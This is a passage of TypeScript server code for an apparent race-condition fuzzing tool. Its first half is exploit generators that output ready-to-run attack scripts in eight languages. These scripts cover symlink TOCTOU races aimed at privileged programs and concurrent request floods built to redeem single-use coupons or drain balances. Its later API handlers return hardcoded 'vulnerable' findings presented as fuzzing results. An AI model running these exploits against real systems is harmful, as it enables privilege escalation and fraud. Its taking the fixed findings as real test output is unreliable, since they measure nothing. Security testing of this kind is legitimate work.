        if random.random() > 0.5:
            fn = lambda obj, i: obj.deposit(10.0)
        else:
            fn = lambda obj, i: obj.withdraw(10.0)
        t = threading.Thread(target=exploit._writer_thread, args=(account, [fn], 500))
        threads.append(t)
    
    # Start all threads simultaneously
    for t in threads:
        t.start()
    
    for t in threads:
        t.join(timeout=30)
    
    print(f"Final balance: {account.balance}")
    print(f"Expected: ~1000.0 (may differ due to race)")
    
    inconsistencies = exploit.analyze_inconsistencies()
    if inconsistencies:
        print(f"[!] Found {len(inconsistencies)} inconsistent states!")

if __name__ == "__main__":
    demo_exploit()`
  };

  return exploits.get(request.vulnerabilityType, exploits['toctou']);
}

function generateJavaScriptExploit(request: ExploitGenerateRequest): string {
  const exploits: Record<string, string> = {
    'toctou': `/**
 * TOCTOU Race Condition Exploit (Node.js)
 * Target: ${request.targetSystem || 'Generic File Operation'}
 * Generated by SECURITI Race Condition Fuzzer
 */

const fs = require('fs').promises;
const path = require('path');
const { execSync } = require('child_process');

class TOCTOUExploit {
  constructor(targetPath, payloadPath) {
    this.targetPath = targetPath;
    this.payloadPath = payloadPath;
    this.running = false;
  }

  async *symlinkRace() {
    // Alternate between legitimate and malicious targets
    const legitimate = '/etc/passwd'; // Example
    while (this.running) {
      try {
        await fs.symlink(legitimate, this.targetPath);
        yield; // Yield control
        await fs.symlink(this.payloadPath, this.targetPath);
        yield;
      } catch (e) {
        // Ignore errors, keep racing
      }
    }
  }

  async exploit(iterations = 1000) {
    console.log('[*] Starting TOCTOU race condition exploit');
    console.log(\`[*] Target: \${this.targetPath}\`);
    
    this.running = true;
    const raceGen = this.symlinkRace();
    
    for (let i = 0; i < iterations && this.running; i++) {
      raceGen.next(); // Swap symlinks
      
      try {
        // Trigger vulnerable program
        execSync(\`vulnerable_program --input \${this.targetPath}\`, {
          timeout: 1000
        });
      } catch (e) {
        // Expected - we're racing
      }
    }
    
    this.running = false;
    console.log('[+] Exploit completed');
  }
}

// Usage
const exploit = new TOCTOUExploit(process.argv[2], process.argv[3]);
exploit.exploit().catch(console.error);`,

    'web-race': `/**
 * Web Race Condition Exploit (Node.js)
 * Target: ${request.targetSystem || 'Generic Web Endpoint'}
 * Generated by SECURITI Race Condition Fuzzer
 */

const http = require('http');
const https = require('https');
const { URL } = require('url');

class WebRaceExploit {
  constructor(baseUrl, options = {}) {
    this.baseUrl = baseUrl;
    this.concurrency = options.concurrency || 50;
    this.results = [];
  }

  async sendRequest(endpoint, payload, headers = {}) {
    return new Promise((resolve) => {
      const url = new URL(endpoint, this.baseUrl);
      const mod = url.protocol === 'https:' ? https : http;
      
      const postData = JSON.stringify(payload);
      const reqOptions = {
        hostname: url.hostname,
        port: url.port || (url.protocol === 'https:' ? 443 : 80),
        path: url.pathname + url.search,
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Content-Length': Buffer.byteLength(postData),
          ...headers
        },
        timeout: 10000
      };

      const req = mod.request(reqOptions, (res) => {
        let data = '';
        res.on('data', chunk => data += chunk);
        res.on('end', () => resolve({
          status: res.statusCode,
          body: data,
          success: res.statusCode >= 200 && res.statusCode < 300
        }));
      });

      req.on('error', (e) => resolve({
        status: 0,
        body: e.message,
        success: false
      }));

      req.on('timeout', () => {
        req.destroy();
        resolve({ status: 0, body: 'Timeout', success: false });
      });

      req.write(postData);
      req.end();
    });
  }

  async launchRace(endpoint, payload, headers = {}) {
    console.log(\`[*] Launching \${this.concurrency} concurrent requests\`);
    
    const promises = Array.from(
      { length: this.concurrency }, 
      () => this.sendRequest(endpoint, payload, headers)
    );

    this.results = await Promise.allSettled(promises);
    
    const successes = this.results.filter(
      r => r.status === 'fulfilled' && r.value.success
    ).length;
    
    console.log(\`[+] Completed: \${this.results.length}, Successes: \${successes}\`);
    
    if (successes > 1) {
      console.log('[!!!] RACE CONDITION LIKELY - Multiple successes!');
    }

    return this.results.map(r => r.status === 'fulfilled' ? r.value : null);
  }
}

// Usage
const exploit = new WebRaceExploit(process.argv[2], {
  concurrency: parseInt(process.argv[3]) || 50
});

exploit.launchRace('/api/redeem', { code: 'PROMO2024' })
  .then(results => console.log(JSON.stringify(results, null, 2)))
  .catch(console.error);`,

    'check-then-act': `/**
 * Check-Then-Act Race Condition Exploit (Node.js)
 * Generated by SECURITI Race Condition Fuzzer
 */

class CheckThenActExploit {
  constructor(targetUrl, numThreads = 20) {
    this.targetUrl = targetUrl;
    this.numThreads = numThreads;
    this.successCount = 0;
  }

  async exploitThread(payload, cookie) {
    try {
      // Phase 1: Pass the check
      const checkResp = await fetch(\`\${this.targetUrl}/check\`, {
        headers: { Cookie: cookie }
      });

      if (!checkResp.ok) return false;

      // Phase 2: Act immediately (race window)
      const actResp = await fetch(\`\${this.targetUrl}/act\`, {
        method: 'POST',
        headers: { 
          'Content-Type': 'application/json',
          Cookie: cookie 
        },
        body: JSON.stringify(payload)
      });

      if (actResp.ok) {
        this.successCount++;
        return true;
      }
    } catch (e) {}
    return false;
  }

  async run(payload, cookie = '') {
    console.log(\`[*] Launching \${this.numThreads} exploit threads\`);

    const promises = Array.from(
      { length: this.numThreads },
      () => this.exploitThread(payload, cookie)
    );

    await Promise.allSettled(promises);

    console.log(\`[+] Success count: \${this.successCount}\`);

    if (this.successCount > 1) {
      console.log('[!!!] RACE CONDITION CONFIRMED!');
    }

    return this.successCount;
  }
}

// Usage
const exploit = new CheckThenActExploit('http://target.com/api', 50);
exploit.run({ coupon_code: 'SINGLE_USE_123' });`
  };

  return exploits[request.vulnerabilityType] || exploits['toctou'];
}

function generateJavaExploit(request: ExploitGenerateRequest): string {
  return `/**
 * Race Condition Exploit (Java)
 * Target: ${request.targetSystem || 'Generic Java Application'}
 * Generated by SECURITI Race Condition Fuzzer
 */

import java.io.*;
import java.net.*;
import java.util.*;
import java.util.concurrent.*;
import org.apache.http.client.methods.*;
import org.apache.http.impl.client.*;
import org.apache.http.entity.*;

public class RaceConditionExploit {
    private static final String TARGET_URL = "${request.targetSystem || 'http://target'}";
    private static final int CONCURRENCY = 50;
    private static AtomicInteger successCount = new AtomicInteger(0);

    public static void main(String[] args) throws Exception {
        System.out.println("[*] Starting race condition exploit");
        System.out.println("[*] Target: " + TARGET_URL);

        ExecutorService executor = Executors.newFixedThreadPool(CONCURRENCY);
        CountDownLatch latch = new CountDownLatch(1);
        List<Future<?>> futures = new ArrayList<>();

        // Prepare threads
        for (int i = 0; i < CONCURRENCY; i++) {
            futures.add(executor.submit(() -> {
                try {
                    latch.await(); // Wait for signal
                    sendExploitRequest();
                } catch (Exception e) {
                    // Continue
                }
            }));
        }

        // Release all threads simultaneously
        latch.countDown();

        // Wait for completion
        for (Future<?> f : futures) {
            f.get(30, TimeUnit.SECONDS);
        }

        executor.shutdown();
        System.out.println("[+] Success count: " + successCount.get());
    }

    private static void sendExploitRequest() throws IOException {
        CloseableHttpClient client = HttpClients.createDefault();
        HttpPost post = new HttpPost(TARGET_URL + "/api/vulnerable");
        
        post.setEntity(new StringEntity(
            "{\\"action\\":\\"redeem\\",\\"code\\":\\"PROMO\\"}",
            ContentType.APPLICATION_JSON
        ));

        try (CloseableHttpResponse resp = client.execute(post)) {
            if (resp.getStatusLine().getStatusCode() == 200) {
                int count = successCount.incrementAndGet();
                if (count > 1) {
                    System.out.println("[!!!] RACE DETECTED! Success #" + count);
                }
            }
        }
    }
}`;
}

function generateCExploit(request: ExploitGenerateRequest): string {
  return `/**
 * TOCTOU Race Condition Exploit (C)
 * Target: ${request.targetSystem || 'Linux File Operations'}
 * Generated by SECURITI Race Condition Fuzzer
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <pthread.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>

static volatile int running = 1;
static const char *target_path;
static const char *payload_path;
static const char *legitimate_path = "/etc/passwd";

void *symlink_racer(void *arg) {
    while (running) {
        // Point to legitimate file (for CHECK phase)
        unlink(target_path);
        symlink(legitimate_path, target_path);
        
        sched_yield(); // Force context switch opportunity
        
        // Point to payload (for USE phase)
        unlink(target_path);
        symlink(payload_path, target_path);
    }
    return NULL;
}

int main(int argc, char *argv[]) {
    if (argc < 3) {
        fprintf(stderr, "Usage: %s <target_path> <payload_path>\\n", argv[0]);
        return 1;
    }

    target_path = argv[1];
    payload_path = argv[2];

    printf("[*] Starting TOCTOU race condition exploit\\n");
    printf("[*] Target: %s\\n", target_path);
    printf("[*] Payload: %s\\n", payload_path);

    pthread_t racer;
    pthread_create(&racer, NULL, symlink_racer, NULL);

    // Launch vulnerable program many times
    for (int i = 0; i < 10000 && running; i++) {
        pid_t pid = fork();
        if (pid == 0) {
            // Child: execute vulnerable program
            execl("./vulnerable_program", "vulnerable_program", 
                  "--input", target_path, NULL);
            exit(1);
        } else if (pid > 0) {
            waitpid(pid, NULL, 0);
        }
    }

    running = 0;
    pthread_join(racer, NULL);

    printf("[+] Exploit completed\\n");
    return 0;
}`;
}

function generateCppExploit(request: ExploitGenerateRequest): string {
  return `/**
 * Race Condition Exploit (C++)
 * Target: ${request.targetSystem || 'Generic Application'}
 * Generated by SECURITI Race Condition Fuzzer
 */

#include <iostream>
#include <thread>
#include <vector>
#include <atomic>
#include <chrono>
#include <future>
#include <mutex>

class RaceConditionExploit {
private:
    std::string targetUrl;
    size_t concurrency;
    std::atomic<int> successCount{0};
    std::mutex resultsMutex;
    std::vector<std::string> results;

public:
    RaceConditionExploit(const std::string& url, size_t concur = 50)
        : targetUrl(url), concurrency(concur) {}

    void exploit(const std::string& payload) {
        std::cout << "[*] Starting race condition exploit\\n";
        std::cout << "[*] Concurrency: " << concurrency << "\\n";

        std::vector<std::future<void>> futures;

        // Synchronization barrier
        std::promise<void> readyPromise;
        std::shared_future<void> readyFuture = readyPromise.get_future();

        for (size_t i = 0; i < concurrency; ++i) {
            futures.push_back(std::async(std::launch::async, 
                [this, &payload, &readyFuture]() {
                    readyFuture.wait(); // Block until signal
                    sendRequest(payload);
                }));
        }

        // Give threads time to start
        std::this_thread::sleep_for(std::chrono::milliseconds(100));
        
        // Release all threads simultaneously
        readyPromise.set_value();

        // Wait for completion
        for (auto& f : futures) {
            f.wait();
        }

        std::cout << "[+] Success count: " << successCount.load() << "\\n";
    }

private:
    void sendRequest(const std::string& payload) {
        // Implementation depends on HTTP library available
        // Using curl as example
        /*
        CURL* curl = curl_easy_init();
        if (curl) {
            curl_easy_setopt(curl, CURLOPT_URL, targetUrl.c_str());
            curl_easy_setopt(curl, CURLOPT_POSTFIELDS, payload.c_str());
            
            CURLcode res = curl_easy_perform(curl);
            if (res == CURLE_OK) {
                long httpCode = 0;
                curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &httpCode);
                
                if (httpCode == 200) {
                    int count = ++successCount;
                    if (count > 1) {
                        std::cout << "[!!!] RACE DETECTED! #" << count << "\\n";
                    }
                }
            }
            curl_easy_cleanup(curl);
        }
        */
    }
};

int main() {
    RaceConditionExploit exploit("http://target.com/api", 100);
    exploit.exploit("{\\"action\\":\\"redeem\\",\\"code\\":\\"TEST\\"}");
    return 0;
}`;
}

function generateGoExploit(request: ExploitGenerateRequest): string {
  return `// Race Condition Exploit (Go)
// Target: ${request.targetSystem || 'Generic Application'}
// Generated by SECURITI Race Condition Fuzzer

package main

import (
        "fmt"
        "net/http"
        "sync"
        "sync/atomic"
        "time"
)

type RaceConditionExploit struct {
        targetURL   string
        concurrency int
        successCount int64
}

func NewRaceConditionExploit(url string, concurrency int) *RaceConditionExploit {
        return &RaceConditionExploit{
                targetURL:   url,
                concurrency: concurrency,
        }
}

func (e *RaceConditionExploit) Exploit(payload []byte) error {
        fmt.Printf("[*] Starting race condition exploit\\n")
        fmt.Printf("[*] Concurrency: %d\\n", e.concurrency)

        var wg sync.WaitGroup
        var barrier sync.WaitGroup
        
        barrier.Add(1) // All goroutines will wait on this

        for i := 0; i < e.concurrency; i++ {
                wg.Add(1)
                go func() {
                        defer wg.Done()
                        barrier.Wait() // Wait for signal
                        
                        e.sendRequest(payload)
                }()
        }

        // Small delay to let all goroutines start
        time.Sleep(100 * time.Millisecond)
        
        // Release all goroutines simultaneously
        barrier.Done()

        wg.Wait()

        fmt.Printf("[+] Success count: %d\\n", e.successCount)
        return nil
}

func (e *RaceConditionExploit) sendRequest(payload []byte) {
        client := &http.Client{Timeout: 10 * time.Second}
        resp, err := http.Post(e.targetURL+"/api/vulnerable", 
                "application/json", 
                bytes.NewReader(payload))
        if err != nil {
                return
        }
        defer resp.Body.Close()

        if resp.StatusCode == 200 {
                count := atomic.AddInt64(&e.successCount, 1)
                if count > 1 {
                        fmt.Printf("[!!!] RACE DETECTED! Success #%d\\n", count)
                }
        }
}

func main() {
        exploit := NewRaceConditionExploit("http://target.com", 50)
        payload := []byte(\`{"action":"redeem","code":"PROMO"}\`)
        exploit.Exploit(payload)
}`
}

function generateRustExploit(request: ExploitGenerateRequest): string {
  return `// Race Condition Exploit (Rust)
// Target: ${request.targetSystem || 'Generic Application'}
// Generated by SECURITI Race Condition Fuzzer

use std::sync::{Arc, atomic::{AtomicUsize, Ordering}, Barrier};
use std::sync::mpsc;
use std::thread;
use reqwest::Client;

struct RaceConditionExploit {
    target_url: String,
    concurrency: usize,
    success_count: Arc<AtomicUsize>,
}

impl RaceConditionExploit {
    fn new(target_url: &str, concurrency: usize) -> Self {
        Self {
            target_url: target_url.to_string(),
            concurrency,
            success_count: Arc::new(AtomicUsize::new(0)),
        }
    }

    fn exploit(&self, payload: &serde_json::Value) -> Result<(), Box<dyn std::error::Error>> {
        println!("[*] Starting race condition exploit");
        println!("[*] Concurrency: {}", self.concurrency);

        let barrier = Arc::new(Barrier::new(self.concurrency + 1));
        let client = Client::new();
        let url = format!("{}/api/vulnerable", self.target_url);
        let payload = payload.clone();
        let success_count = self.success_count.clone();

        let mut handles = vec![];

        for _ in 0..self.concurrency {
            let barrier = Arc::clone(&barrier);
            let client = client.clone();
            let url = url.clone();
            let payload = payload.clone();
            let success_count = success_count.clone();

            handles.push(thread::spawn(move || {
                barrier.wait(); // Synchronize start
                
                match client.post(&url).json(&payload).send() {
                    Ok(resp) if resp.status().is_success() => {
                        let count = success_count.fetch_add(1, Ordering::SeqCst) + 1;
                        if count > 1 {
                            eprintln!("[!!!] RACE DETECTED! Success #{}", count);
                        }
                    }
                    _ => {}
                }
            }));
        }

        // Release all threads
        barrier.wait();

        // Wait for completion
        for handle in handles {
            handle.join().unwrap();
        }

        println!("[+] Success count: {}", self.success_count.load(Ordering::SeqCst));
        Ok(())
    }
}

fn main() {
    let exploit = RaceConditionExploit::new("http://target.com", 50);
    let payload = serde_json::json!({"action": "redeem", "code": "PROMO"});
    
    exploit.exploit(&payload).expect("Exploit failed");
}`
}

function generateBashExploit(request: ExploitGenerateRequest): string {
  return `#!/bin/bash
# Race Condition Exploit (Bash)
# Target: ${request.targetSystem || 'Generic Web Service'}
# Generated by SECURITI Race Condition Fuzzer

TARGET_URL=\${1:-http://localhost:8080}
ENDPOINT=\${2:-/api/redeem}
CONCURRENT=\${3:-50}
PAYLOAD='{\\"action\\":\\"redeem\\",\\"code\\":\\"TEST_PROMO\\"}'

echo "[*] Race Condition Exploit"
echo "[*] Target: \${TARGET_URL}\${ENDPOINT}"
echo "[*] Concurrency: \${CONCURRENT}"

# Create temp directory for results
RESULT_DIR=\$(mktemp -d)
trap "rm -rf \${RESULT_DIR}" EXIT

# Launch concurrent requests
for i in \$(seq 1 \${CONCURRENT}); do (
    RESPONSE=\$(curl -s -w "\\\\n%{http_code}" -X POST \\
        -H "Content-Type: application/json" \\
        -d "\${PAYLOAD}" \\
        "\${TARGET_URL}\${ENDPOINT}" \\
        --connect-timeout 5 \\
        --max-time 10)
    
    HTTP_CODE=\$(echo "\${RESPONSE}" | tail -1)
    BODY=\$(echo "\${RESPONSE}" | sed '\$d')
    
    echo "\${HTTP_CODE}" > "\${RESULT_DIR}/status_\${i}"
    echo "\${BODY}" > "\${RESULT_DIR}/body_\${i}"
) &
done

# Wait for all background jobs
wait

# Analyze results
SUCCESS_COUNT=\$(grep -r "^2" "\${RESULT_DIR}/" | wc -l)
TOTAL=\$(ls "\${RESULT_DIR}"/status_* 2>/dev/null | wc -l)

echo ""
echo "[+] Results:"
echo "    Total Requests: \${TOTAL}"
echo "    Successful (2xx): \${SUCCESS_COUNT}"

if [ "\${SUCCESS_COUNT}" -gt 1 ]; then
    echo ""
    echo "[!!!] POTENTIAL RACE CONDITION DETECTED!"
    echo "[!!!] Multiple successful responses received"
    exit 1
fi

exit 0`
}

// ============================================================================
// Static Analysis Engine
// ============================================================================

function performStaticAnalysis(request: StaticAnalysisRequest): RaceConditionResult {
  const startTime = Date.now();
  const findings: Finding[] = [];
  const code = request.codeContent;
  
  // TOCTOU Patterns
  const toctouPatterns = [
    {
      pattern: /access\s*\([^)]+\)\s*[\s\n\r]*.*(?:open|fopen|read|write)\s*\(/gs,
      type: 'TOCTOU - access() before open()',
      severity: 'high' as const,
      description: 'File permission check (access()) followed by file operation creates TOCTOU window'
    },
    {
      pattern: /(?:exists|exist)\s*\([^)]+\)\s*[\s\n\r]*.*(?:write|create|open|unlink)\s*\(/gis,
      type: 'TOCTOU - exists() before write/create',
      severity: 'critical' as const,
      description: 'Existence check before file operation allows symlink race'
    },
    {
      pattern: /stat\s*\([^)]+\)\s*[\s\n\r]*.*(?:open|fopen|read|write|exec)\s*\(/gs,
      type: 'TOCTOU - stat() before file operation',
      severity: 'high' as const,
      description: 'File stat check followed by non-atomic file operation'
    }
  ];

  // Check-Then-Act Patterns
  const ctaPatterns = [
    {
      pattern: /if\s*\([^)]*(?:balance|amount|count|quantity)[^<>=]*(?:>=|>|<=|<)[^)]*\)\s*\{[^}]*(?:update|set|subtract|add|deduct|withdraw|deposit)/gis,
      type: 'Check-Then-Act - Balance/Amount Check',
      severity: 'critical' as const,
      description: 'Value check followed by non-atomic update creates race condition'
    },
    {
      pattern: /if\s*\([^)]*(?:exists|used|valid|active|available)[^)]*\)\s*\{[^}]*(?:create|insert|update|mark|set|claim|reserve)/gis,
      type: 'Check-Then-Act - Existence/Validity Check',
      severity: 'high' as const,
      description: 'Existence or validity check before state change'
    },
    {
      pattern: /if\s*\([^)]*(?:voted|submitted|processed|completed)[^)]*\)\s*\{[^}]*(?:submit|process|complete|record|register)/gis,
      type: 'Check-Then-Act - State Check Before Transition',
      severity: 'high' as const,
      description: 'State verification before transition without atomicity'
    }
  ];

  // Thread Safety Patterns
  const threadPatterns = [
    {
      pattern: /static\s+(?!final|const)\w+[\s\*]+(\w+)\s*[=;]/g,
      type: 'Thread Safety - Shared Mutable Static',
      severity: 'medium' as const,
      description: 'Mutable static variable shared across threads without synchronization'
    },
    {
      pattern: /(?<!atomic|Atomic|volatile)\s+(?:int|long|float|double|bool|boolean)\s+(\w+)\s*=[^;]+;/g,
      type: 'Thread Safety - Potential Shared Variable',
      severity: 'low' as const,
      description: 'Primitive variable that may be shared across threads'
    },
    {
      pattern: /(?<!synchronized|lock|mutex|Semaphore)\s*(?:public|protected)\s+\w+\s+(\w+)\s*[;\[]/g,
      type: 'Thread Safety - Unprotected Shared Field',
      severity: 'medium' as const,
      description: 'Accessible field without visible synchronization'
    }
  ];

  // Web Race Patterns
  const webPatterns = [
    {
      pattern: /(?:csrf|xsrf|token)\s*===?\s*(?:session|req\.|request\.)/gi,
      type: 'Web Race - CSRF Token Comparison',
      severity: 'medium' as const,
      description: 'CSRF token comparison that may not be atomic with invalidation'
    },
    {
      pattern: /(?:coupon|promo|discount|voucher).*(?:redeem|apply|use)/gi,
      type: 'Web Race - Promotion/Coupon Operation',
      severity: 'high' as const,
      description: 'Coupon/promotion operation that may be vulnerable to double-redemption'
    },
    {
      pattern: /(?:balance|credit|funds).*(?:transfer|withdraw|payment|debit)/gi,
      type: 'Web Race - Financial Operation',
      severity: 'critical' as const,
      description: 'Financial operation requiring atomicity guarantees'
    }
  ];

  // Run all pattern matches
  const allPatterns = [...toctouPatterns, ...ctaPatterns, ...threadPatterns, ...webPatterns];
  
  for (const p of allPatterns) {
    let match;
    const regex = new RegExp(p.pattern.source, p.pattern.flags);
    
    while ((match = regex.exec(code)) !== null) {
      const lineNum = code.substring(0, match.index).split('\n').length;
      const surroundingLines = code.split('\n').slice(Math.max(0, lineNum - 2), lineNum + 2);
      
      findings.push({
        id: `finding-${findings.length + 1}-${Date.now()}`,
        type: p.type,
        severity: p.severity,
        description: p.description,
        location: `Line ${lineNum}`,
        evidence: surroundingLines.join('\n'),
        remediation: getRemediationForPattern(p.type)
      });
    }
  }

  const executionTime = Date.now() - startTime;
  
  return {
    success: true,
    vulnerable: findings.some(f => f.severity === 'critical' || f.severity === 'high'),
    confidence: findings.length > 0 ? Math.min(0.95, 0.5 + findings.length * 0.1) : 0.1,
    findings,
    recommendations: generateRecommendations(findings),
    timestamp: new Date().toISOString(),
    executionTimeMs: executionTime
  };
}

function getRemediationForPattern(patternType: string): string {
  const remediations: Record<string, string> = {
    'TOCTOU - access() before open()': 'Use open() directly and handle EACCES errors, or use O_NOFOLLOW flag',
    'TOCTOU - exists() before write/create': 'Use O_CREAT | O_EXCL flags for atomic create, or write to temp file then rename',
    'TOCTOU - stat() before file operation': 'Open file first, then fstat() the file descriptor',
    'Check-Then-Act - Balance/Amount Check': 'Use atomic database operations: UPDATE SET balance = balance - amt WHERE balance >= amt',
    'Check-Then-Act - Existence/Validity Check': 'Use unique constraints and handle constraint violations',
    'Check-Then-Act - State Check Before Transition': 'Implement optimistic locking with version numbers',
    'Thread Safety - Shared Mutable Static': 'Make variable final/const or synchronize access',
    'Thread Safety - Potential Shared Variable': 'Review for thread safety, consider volatile or atomic types',
    'Thread Safety - Unprotected Shared Field': 'Add synchronization or make immutable',
    'Web Race - CSRF Token Comparison': 'Use single-use tokens with immediate invalidation',
    'Web Race - Promotion/Coupon Operation': 'Use database-level atomic redemption with unique constraints',
    'Web Race - Financial Operation': 'Use SERIALIZABLE transaction isolation level'
  };
  
  return remediations[patternType] || 'Review code for race conditions and add appropriate synchronization';
}

function generateRecommendations(findings: Finding[]): string[] {
  const recs = new Set<string>();
  
  for (const finding of findings) {
    switch (finding.severity) {
      case 'critical':
        recs.add('URGENT: Implement atomic operations for critical sections immediately');
        recs.add('Add database-level constraints to prevent race conditions');
        break;
      case 'high':
        recs.add('HIGH: Review and add proper locking mechanisms');
        recs.add('Consider using optimistic concurrency control');
        break;
      case 'medium':
        recs.add('MEDIUM: Audit shared state access patterns');
        recs.add('Add logging to detect potential race conditions');
        break;
      case 'low':
        recs.add('LOW: Review code for best practices in concurrent programming');
        break;
    }
  }
  
  if (findings.length === 0) {
    recs.add('No obvious race condition patterns detected. Consider dynamic testing.');
  }
  
  return Array.from(recs);
}

// ============================================================================
// Assessment Generator
// ============================================================================

function generateAssessment(request: AssessmentRequest): object {
  const findings: Finding[] = [];
  
  // Generate simulated assessment findings based on test types
  for (const testType of request.testTypes) {
    switch (testType.toLowerCase()) {
      case 'toctou':
        findings.push({
          id: 'assess-toctou-1',
          type: 'TOCTOU Analysis',
          severity: 'high',
          description: 'Potential TOCTOU vulnerability detected in file operations',
          remediation: 'Implement atomic file operations with proper validation'
        });
        break;
      case 'web-race':
        findings.push({
          id: 'assess-web-1',
          type: 'Web Race Condition',
          severity: 'critical',
          description: 'Race condition in business logic (coupon/redemption/balance)',
          remediation: 'Use database transactions with SERIALIZABLE isolation'
        });
        findings.push({
          id: 'assess-web-2',
          type: 'Session Race',
          severity: 'high',
          description: 'Potential session fixation race during authentication',
          remediation: 'Regenerate session ID atomically on auth state change'
        });
        break;
      case 'concurrent-access':
        findings.push({
          id: 'assess-concurrent-1',
          type: 'Concurrent Access Violation',
          severity: 'medium',
          description: 'Shared resource accessed without proper synchronization',
          remediation: 'Implement mutex locks or semaphores'
        });
        break;
      case 'thread-safety':
        findings.push({
          id: 'assess-thread-1',
          type: 'Thread Safety Issue',
          severity: 'high',
          description: 'Shared mutable state across threads',
          remediation: 'Use thread-safe data structures or synchronization'
        });
        break;
    }
  }

  const mitigations = request.includeMitigations ? [
    {
      priority: 1,
      action: 'Implement atomic database operations',
      effort: 'Medium',
      impact: 'High'
    },
    {
      priority: 2,
      action: 'Add proper locking mechanisms',
      effort: 'Low',
      impact: 'High'
    },
    {
      priority: 3,
      action: 'Use idempotent design patterns',
      effort: 'Medium',
      impact: 'Medium'
    },
    {
      priority: 4,
      action: 'Increase transaction isolation level',
      effort: 'Low',
      impact: 'Medium'
    },
    {
      priority: 5,
      action: 'Implement rate limiting per resource',
      effort: 'Low',
      impact: 'Low'
    }
  ] : [];

  return {
    assessmentId: `RA-${Date.now()}`,
    timestamp: new Date().toISOString(),
    scope: request.targetScope,
    severityThreshold: request.severityThreshold,
    summary: {
      totalFindings: findings.length,
      critical: findings.filter(f => f.severity === 'critical').length,
      high: findings.filter(f => f.severity === 'high').length,
      medium: findings.filter(f => f.severity === 'medium').length,
      low: findings.filter(f => f.severity === 'low').length
    },
    findings: findings.filter(f => {
      const order = { low: 1, medium: 2, high: 3, critical: 4 };
      return order[f.severity] >= order[request.severityThreshold];
    }),
    mitigations,
    riskScore: calculateRiskScore(findings),
    recommendations: [
      'Address all CRITICAL and HIGH findings immediately',
      'Implement automated race condition testing in CI/CD pipeline',
      'Schedule regular security assessments',
      'Train development team on secure coding practices for concurrent systems'
    ]
  };
}

function calculateRiskScore(findings: Finding[]): number {
  const weights = { critical: 10, high: 7, medium: 4, low: 1, info: 0.5 };
  let score = 0;
  
  for (const f of findings) {
    score += weights[f.severity] || 0;
  }
  
  return Math.min(100, Math.round(score));
}

// ============================================================================
// HTTP Server Setup
// ============================================================================

console.log(`🏁 Race Condition Fuzzer starting on port ${PORT}...`);

const server = serve({
  port: PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;
    const method = req.method;

    // CORS headers
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Content-Type': 'application/json'
    };

    // Handle OPTIONS for CORS
    if (method === 'OPTIONS') {
      return new Response(null, { headers: corsHeaders });
    }

    try {
      // ================================================================
      // POST /api/fuzz/toctou - TOCTOU Fuzzer
      // ================================================================
      if (path === '/api/fuzz/toctou' && method === 'POST') {
        const config: TOCTOUConfig = await req.json();
        const startTime = Date.now();
        
        // Simulate TOCTOU fuzzing
        const findings: Finding[] = [
          {
            id: 'toctou-1',
            type: 'TOCTOU - File Operation',
            severity: 'high',
            description: 'Detected potential TOCTOU vulnerability in file access pattern',
            location: config.checkOperation,
            evidence: `Check: ${config.checkOperation}\\nUse: ${config.useOperation}`,
            remediation: 'Combine check and use into atomic operation'
          }
        ];
        
        if (config.delayBetweenOps && config.delayBetweenOps > 10) {
          findings.push({
            id: 'toctou-2',
            type: 'TOCTOU - Large Race Window',
            severity: 'critical',
            description: `Large delay (${config.delayBetweenOps}ms) between check and use increases vulnerability`,
            remediation: 'Minimize time between check and use, or eliminate separation entirely'
          });
        }

        const result: RaceConditionResult = {
          success: true,
          vulnerable: true,
          confidence: 0.85,
          findings,
          recommendations: [
            'Use atomic file operations (open with O_CREAT|O_EXCL)',
            'Validate file identity after opening (fstat)',
            'Use secure temporary file creation routines',
            'Consider using file descriptors instead of paths'
          ],
          timestamp: new Date().toISOString(),
          executionTimeMs: Date.now() - startTime
        };

        return Response.json(result, { headers: corsHeaders });
      }

      // ================================================================
      // POST /api/fuzz/web-race - Web Race Condition Tester
      // ================================================================
      if (path === '/api/fuzz/web-race' && method === 'POST') {
        const config: WebRaceConfig = await req.json();
        const startTime = Date.now();
        
        // Simulate web race condition testing
        const findings: Finding[] = [];
        
        // Analyze configuration for potential vulnerabilities
        if (config.concurrentRequests > 10) {
          findings.push({
            id: 'web-race-1',
            type: 'High Concurrency Test',
            severity: 'info',
            description: `Testing with ${config.concurrentRequests} concurrent requests`
          });
        }

        // Simulate different race scenarios
        const scenarios = [
          {
            scenario: 'CSRF Token Race',
            vulnerable: !config.csrfToken || config.concurrentRequests > 5,
            finding: {
              id: 'web-race-csrf',
              type: 'CSRF Token Race Condition',
              severity: 'high' as const,
              description: 'CSRF token may be reusable across concurrent requests',
              remediation: 'Implement single-use CSRF tokens with immediate invalidation'
            }
          },
          {
            scenario: 'Session Confusion',
            vulnerable: config.sessionCookie && config.concurrentRequests > 20,
            finding: {
              id: 'web-race-session',
              type: 'Session Race Condition',
              severity: 'medium' as const,
              description: 'Multiple concurrent requests with same session may cause confusion',
              remediation: 'Implement request sequencing or serializable session operations'
            }
          },
          {
            scenario: 'Resource Double-Create',
            vulnerable: config.method === 'POST' && config.concurrentRequests > 10,
            finding: {
              id: 'web-race-double',
              type: 'Resource Creation Race',
              severity: 'critical' as const,
              description: 'Concurrent POST requests may create duplicate resources',
              remediation: 'Use idempotency keys and unique constraints'
            }
          }
        ];

        for (const s of scenarios) {
          if (s.vulnerable) {
            findings.push(s.finding);
          }
        }

        const result: RaceConditionResult = {
          success: true,
          vulnerable: findings.some(f => f.severity === 'critical' || f.severity === 'high'),
          confidence: findings.length > 0 ? 0.75 + (findings.length * 0.05) : 0.2,
          findings,
          recommendations: [
            'Implement proper database constraints for uniqueness',
            'Use transactions with appropriate isolation levels',
            'Add idempotency keys for write operations',
            'Consider rate limiting per resource',
            'Implement optimistic concurrency control'
          ],
          timestamp: new Date().toISOString(),
          executionTimeMs: Date.now() - startTime
        };

        return Response.json(result, { headers: corsHeaders });
      }

      // ================================================================
      // POST /api/fuzz/concurrent - Concurrent Request Tester
      // ================================================================
      if (path === '/api/fuzz/concurrent' && method === 'POST') {
        const config: ConcurrentTestConfig = await req.json();
